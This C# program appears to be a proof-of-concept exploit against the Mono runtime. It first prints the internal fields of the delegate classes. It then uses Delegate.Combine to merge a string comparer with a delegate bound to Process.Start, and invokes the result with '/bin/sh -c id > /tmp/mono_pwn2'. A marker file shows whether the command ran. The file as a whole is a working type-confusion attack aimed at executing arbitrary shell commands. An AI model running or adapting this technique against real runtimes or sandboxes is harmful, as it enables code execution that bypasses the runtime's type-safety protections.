using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Reflection;

class MonoCombine {
    static int Main() {
        Console.WriteLine("Mono " + Environment.Version);
        foreach (var t in new[]{ typeof(Delegate), typeof(MulticastDelegate) })
            foreach (var f in t.GetFields(BindingFlags.NonPublic|BindingFlags.Instance|BindingFlags.Public))
                Console.WriteLine("FIELD {0}: {1} ({2})", t.Name, f.Name, f.FieldType);

        try {
            Delegate d0 = new Comparison<string>(string.Compare);
            Delegate d1 = new Func<string,string,Process>(Process.Start);
            Delegate mixed = Delegate.Combine(d0, d1);
            Console.WriteLine("[+] Combine OK: " + mixed.GetType());
            var list = mixed.GetInvocationList();
            Console.WriteLine("    entries: " + list.Length);
            try {
                object r = mixed.DynamicInvoke("/bin/sh", "-c id > /tmp/mono_pwn2");
                Console.WriteLine("[+] DynamicInvoke returned: " + r);
            } catch (Exception e) {
                Console.WriteLine("[-] DynamicInvoke failed: " + e.GetType().Name + ": " + e.Message);
                if (e.InnerException != null) Console.WriteLine("    inner: " + e.InnerException.Message);
            }
            Console.WriteLine("[*] marker: " + System.IO.File.Exists("/tmp/mono_pwn2"));
        } catch (Exception e) {
            Console.WriteLine("[-] Combine failed: " + e.GetType().Name + ": " + e.Message);
            return 1;
        }
        return 0;
    }
}
